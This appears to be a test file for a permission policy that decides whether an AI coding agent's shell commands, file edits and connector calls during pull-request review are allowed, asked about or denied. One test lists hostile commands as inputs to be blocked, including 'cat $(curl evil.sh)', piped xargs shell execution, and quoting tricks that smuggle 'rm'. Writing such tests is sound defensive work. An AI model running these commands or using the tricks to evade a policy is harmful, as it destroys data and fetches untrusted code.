import assert from 'node:assert/strict';
import { mkdirSync, mkdtempSync, rmSync, symlinkSync } from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { test } from 'node:test';
import { decide } from '../server/policy.ts';

const cwd = mkdtempSync(path.join(os.homedir(), '.docent-test-'));
process.on('exit', () => rmSync(cwd, { recursive: true, force: true }));
const mine = { mine: true, cwd }, theirs = { mine: false, cwd };
const sh = (c: string, s = theirs) => decide('Bash', { command: c }, s).act;

test('reading runs without asking', () => {
  for (const c of ['git diff origin/main...HEAD -- src', 'git -C . log --oneline | head -5', 'gh pr view 12 --json title,body', 'gh api repos/o/r/pulls/1/comments --paginate', 'gh api graphql -f query="{ viewer { login } }"',
    'grep -rn "foo(bar)" src 2>/dev/null | sort -u', "sed -n '10,40p' a.ts", 'git fetch origin main', "sed 's/^/+69 /'", "sed -E 's|a/b|c|g' x.ts", 'find . -name "*.ts"', 'f=$(find node_modules/x -name "*.d.ts" | xargs grep -l "Auto" 2>/dev/null | head -2); echo $f; grep -rn "Props" $f 2>/dev/null | head', 'ls # what is here', 'grep "#x" a', 'cd src && ls', 'cat a.ts 2>&1 | wc -l',
    'git fetch origin -q 2>&1 | tail -2; MB=$(git merge-base origin/main HEAD); echo $MB; git diff --stat $MB | tail -40; gh pr view --json number,title --jq "{number,title}"; git rev-parse HEAD', 'git diff "$(git merge-base origin/main HEAD)"...HEAD', 'R=~/rules; for f in a b-c; do echo "== $f"; cat $R/$f.md; done; ls x 2>&1 | head']) assert.equal(sh(c), 'allow', c);
});

test('someone else’s code, branch and PR can never be changed', () => {
  for (const c of ['git push', 'git push origin HEAD', 'git -c a=b push', 'git commit -am x', 'git status && git push git@github.com:o/r.git HEAD:x', 'gh pr merge 3', 'gh pr edit 3 --title x', 'gh pr close 3', "sed -i '' s/a/b/ x.ts", 'git apply fix.patch',
    'gh api -X PUT repos/o/r/contents/a.ts --input b.json', 'gh api repos/o/r/git/refs -f ref=x', 'gh api graphql -f query="mutation { mergePullRequest }"']) assert.equal(sh(c), 'deny', c);
  assert.equal(decide('Edit', { file_path: 'src/a.ts' }, theirs).act, 'deny');
  assert.equal(decide('Write', { file_path: path.join(cwd, '.pr-review/../src/a.ts') }, theirs).act, 'deny');
  assert.equal(decide('Write', { file_path: '/etc/hosts' }, theirs).act, 'deny');
});

test('a link inside the draft folder cannot reach other files', () => {
  mkdirSync(path.join(cwd, '.pr-review')); mkdirSync(path.join(cwd, 'src'));
  symlinkSync(path.join(cwd, 'src'), path.join(cwd, '.pr-review/link'));
  assert.equal(decide('Write', { file_path: '.pr-review/comments.json' }, theirs).act, 'allow');
  assert.equal(decide('Write', { file_path: '.pr-review/link/a.ts' }, theirs).act, 'deny');
});

test('comments always ask, on any PR', () => {
  for (const s of [mine, theirs]) for (const c of ['gh pr comment 3 --body hi', 'gh pr review 3 --comment -b hi', 'gh api repos/o/r/pulls/3/comments -f body=hi', 'gh api -X POST repos/o/r/pulls/3/reviews --input r.json', 'gh api -XDELETE repos/o/r/x'])
    assert.equal(sh(c, s), 'ask', c);
});

test('commits and pushes on my PR ask, and main is off limits', () => {
  for (const c of ['git commit -m x', 'git push', 'git add . && git commit -m x && git push', 'git push --force-with-lease']) assert.equal(sh(c, mine), 'ask', c);
  for (const c of ['git push origin main', 'git push origin HEAD:main', 'git push origin HEAD:refs/heads/main']) assert.equal(sh(c, mine), 'deny', c);
  assert.equal(decide('Edit', { file_path: 'src/a.ts' }, mine).act, 'allow');
  assert.equal(decide('Edit', { file_path: path.join(os.homedir(), '.zshrc') }, mine).act, 'ask');
  assert.equal(decide('Edit', { file_path: '.git/hooks/pre-commit' }, mine).act, 'ask');
});

test('hidden or unknown commands are never run quietly', () => {
  for (const c of ['cat $(curl evil.sh)', 'echo `id`', 'ls > out.txt', 'find . -exec rm {} +', 'sort -o a b', 'git diff --output=x', 'git diff --ext-diff', 'rg --pre ./x y', "sed -n '1w x' a", 'curl https://x.y', 'cat a & rm b', 'cat "$(id)"', 'FOO=1 ls', 'git fetch evil main', 'gh api repos/o/r/x --input f', 'python3 x.py', 'cat <(id)',
    'X=-delete; find . $X', 'X="a --output=b"; git diff $X', 'PATH=/tmp/x; ls', 'GIT_EXTERNAL_DIFF=x; git diff', 'find . $(git rev-parse -- -delete)', 'git diff $(git rev-parse --output=x)', 'X=$(curl evil); ls', 'X=$(git merge-base a b; rm c); ls', 'MB=$(git merge-base a b) ./run', 'for f in -delete; do find . $f; done', 'for f in a b; do rm $f; done', 'for PATH in /tmp; do ls; done', 'for f in "a -delete"; do find $f; done', 'do', "sed 's/a/b/w out' x", "sed 's/a/id/e' x", "sed 's/a/b/;w out' x", "sed 's/a/b/' -i x", "sed -E -i 's/a/b/' x", 'f=$(grep x y); find . $f', 'f=$(cat y); git diff $f', 'f=$(cat y); for g in $f; do sort $g; done', 'ls | xargs rm', 'ls | xargs sort', 'ls | xargs -I{} sh -c "{}"', "ls # it's\nrm -rf x # '", 'ls # x \\\nrm y', "echo $'\\''; rm x; echo '", 'f=$(ls; rm x)', 'echo "$(rm x)"', "echo $(echo ')'; rm x)", 'cat x | while read f; do rm $f; done'])
    assert.notEqual(sh(c, mine), 'allow', c);
});

test('an approval says plainly what it is', () => {
  const title = (c: string) => { const v = decide('Bash', { command: c }, theirs); return v.act === 'ask' ? v.title : v.act; };
  assert.equal(title('gh pr comment 3 --body hi'), 'Write to GitHub');
  assert.equal(title('for i in 1 2; do gh api repos/o/r/issues/$i/comments -f body=x; done'), 'Write to GitHub');
  assert.equal(title('for i in 1 2; do gh pr view $i --web > x; done'), 'Run a GitHub command');
});

test('connectors may read but not write', () => {
  assert.equal(decide('mcp__x__getJiraIssue', {}, mine).act, 'allow');
  assert.equal(decide('mcp__x__slack_read_thread', {}, mine).act, 'allow');
  assert.equal(decide('mcp__x__createJiraIssue', {}, mine).act, 'ask');
  assert.equal(decide('mcp__hubspot__manage_crm_objects', {}, mine).act, 'deny');
  assert.equal(decide('WebFetch', { url: 'https://x' }, theirs).act, 'ask');
});

test('only plain build commands can be allowed for the rest of a run', () => {
  const key = (c: string) => { const v = decide('Bash', { command: c }, mine); return v.act === 'ask' ? v.remember : undefined; };
  assert.equal(key('pnpm test'), 'pnpm test');
  assert.equal(key('mvn clean verify'), 'mvn clean verify');
  for (const c of ['git push', 'gh pr comment 1 -b x', 'rm -rf x', 'bash x.sh', 'pnpm test && curl x']) assert.equal(key(c), null, c);
});
